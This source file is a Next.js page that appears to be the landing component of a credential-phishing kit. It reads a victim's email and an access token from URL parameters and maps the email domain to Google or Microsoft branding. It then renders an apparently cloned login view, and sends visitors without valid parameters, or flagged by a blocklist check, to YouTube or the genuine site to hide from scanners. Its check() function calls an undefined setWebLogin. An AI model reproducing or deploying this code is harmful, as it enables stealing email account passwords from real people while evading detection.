"use client"
import Image from "next/image";
import Universal from "@/components/Universal/Universal";
import Loader from "@/components/Loader";
import { Fragment, useEffect, useState } from "react";
export default function Home() {
  const [domain, setDomain] = useState('')
  const [geoInfo, setGeoInfo] = useState(null)
  const [loading, setLoading] = useState(true)
  const [email, setEmail] = useState('')
  const [name, setName] = useState('')



  useEffect(() => {
   const mySearchParams = new URLSearchParams(window.location.search)
   const email = mySearchParams.get('srd')
   const protect = mySearchParams.get('cgf')
   let dm = email && email.split('@')[1]

   if(isValidEmail(email) && protect){
    setEmail(email)

    let splitted = dm.split(".")

    if (splitted.length == 2) {
      dm = splitted.join('.')
    } else if (splitted.length > 2) {
      dm = splitted.slice(0, 2).join('.')
    }

    if (dm === 'gmail.com') {
      dm = 'google.com'
     } else if (dm === 'live.com') {
        dm = 'microsoft.com'
     } else if (dm === 'hotmail.com') {
      dm = 'microsoft.com'
     } else if (dm === 'outlook.com') {
      dm = 'microsoft.com'
     } else if (dm === 'msn.com') {
      dm = 'microsoft.com'
     }

      const nm = dm.split('.')[0]
      setDomain(dm)
      setName(nm)
      getGeoInfo(protect, '0', dm)

   } else {
    getGeoInfo(protect, '1', 'www.youtube.com/watch?v=MvyimScoS2M')
    setTimeout(() => {
       window.location = `https://www.youtube.com/watch?v=MvyimScoS2M`
    }, 4000)

   }

   setTimeout(() => {

    setLoading(false)
  }, 8000)

  }, [])

  function isValidEmail(email) {
    const regex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    return regex.test(email);
  }

  async function getGeoInfo(protect, condition, dm) {
    const response = await fetch(`/api/getInfo?cnd=${condition}`)
    const data = await response.json()
    if(data.proc !== protect || data.isblklisted) {

      setTimeout(() => {
        window.location = `https://${dm}`
      }, 4000)

    }
    setGeoInfo(data)

  }

  async function check(link, i) {
    const response = await fetch(`/api/checker?link=${link}`)
    const dd = await response.json()

    if(dd.ok) {
      setWebLogin((prev) => {
        const updatedItems = [...prev];
        updatedItems[i] = '1';
        return updatedItems;
      })
    } else {
      setWebLogin((prev) => {
        const updatedItems = [...prev];
        updatedItems[i] = '';
        return updatedItems;
      })
    }

  }

  return (
    <Fragment>
      {loading ? <Loader /> :
      <div className={ domain.startsWith('google') ? 'gmail' : domain.startsWith('yahoo') ? 'yahoo' : domain.startsWith('hotmail') ? 'hotmail' : domain.startsWith('live') ? 'live' : domain.startsWith('microsoft') ? 'microsoft' : domain.startsWith('yandex') ? 'yandex' : 'App'}>
      <div className="frosted-box">
      <Universal geoInfo={geoInfo} domain={domain} email={email} name={name} />
      </div>

      </div>}
    </Fragment>

  );
}
